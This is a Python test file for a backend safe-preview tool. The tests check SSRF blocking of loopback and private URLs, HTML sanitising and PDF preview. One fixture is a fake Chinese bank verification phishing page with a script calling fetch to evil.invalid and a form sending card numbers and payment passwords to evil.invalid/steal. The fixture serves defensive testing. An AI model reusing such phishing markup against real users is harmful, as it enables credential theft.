import base64
from pathlib import Path
from fastapi.testclient import TestClient

from backend.main import create_app
from backend.safe_preview import _SafeHtmlSanitizer, _wrap_sandbox_html, _validate_public_url
from backend.message_analysis import AnalysisError
import pytest


def test_ssrf_blocks_private_and_loopback():
    for bad in [
        'http://127.0.0.1:18765/',
        'http://localhost/admin',
        'http://192.168.1.1/',
        'http://10.0.0.1/internal',
        'http://[::1]/',
        'ftp://example.com/a',
    ]:
        with pytest.raises(AnalysisError):
            _validate_public_url(bad)


def test_html_sanitizer_strips_scripts_and_detects_phishing_form():
    html = (
        '<html><head><title>工商银行安全核验</title>'
        '<script>alert("xss");fetch("https://evil.invalid")</script>'
        '<meta http-equiv="refresh" content="0;url=https://evil.invalid">'
        '</head><body>'
        '<h1>身份核验</h1>'
        '<img src="https://tracker.invalid/pixel.gif" alt="logo">'
        '<form action="https://evil.invalid/steal">'
        '<input type="text" name="bank_card" placeholder="请输入银行卡号">'
        '<input type="password" placeholder="支付密码">'
        '<button type="submit">立即提交</button>'
        '</form>'
        '<a href="https://icbc-verify.invalid/next">下一步</a>'
        '<iframe src="https://evil.invalid/frame"></iframe>'
        '</body></html>'
    )
    parser = _SafeHtmlSanitizer('https://demo.invalid/')
    parser.feed(html)
    parser.close()

    assert ''.join(parser.title_parts) == '工商银行安全核验'
    assert parser.script_count == 1
    assert parser.iframe_count == 1
    assert parser.form_count == 1
    assert 'evil.invalid' in parser.meta_refresh
    assert len(parser.sensitive_fields) >= 2
    assert any(l['href'] == 'https://icbc-verify.invalid/next' for l in parser.links)

    wrapped = _wrap_sandbox_html('test', ''.join(parser.html_parts))
    assert '<script' not in wrapped.lower()
    assert '<iframe' not in wrapped.lower()
    assert '<form' not in wrapped.lower()
    assert '<img' not in wrapped.lower()
    assert "default-src 'none'" in wrapped


def test_api_safe_preview_blocks_ssrf_and_pdf_preview_renders():
    app = create_app()
    client = TestClient(app)

    r_ssrf = client.post('/api/tools/safe-preview', json={'url': 'http://127.0.0.1:18765/'})
    assert r_ssrf.status_code == 403

    r_bad_pdf = client.post('/api/tools/pdf-preview', json={'pdf': base64.b64encode(b'not a pdf file at all').decode()})
    assert r_bad_pdf.status_code == 400

    sample_pdf = Path(__file__).resolve().parents[1] / 'demo' / 'toolbox' / 'files' / 'normal.pdf'
    b64_pdf = base64.b64encode(sample_pdf.read_bytes()).decode()
    r_ok_pdf = client.post('/api/tools/pdf-preview', json={'pdf': f'data:application/pdf;base64,{b64_pdf}'})
    assert r_ok_pdf.status_code == 200
    body = r_ok_pdf.json()
    assert body['total_pages'] == 1
    assert body['rendered'] == 1
    assert body['pages'][0]['data_url'].startswith('data:image/png;base64,')
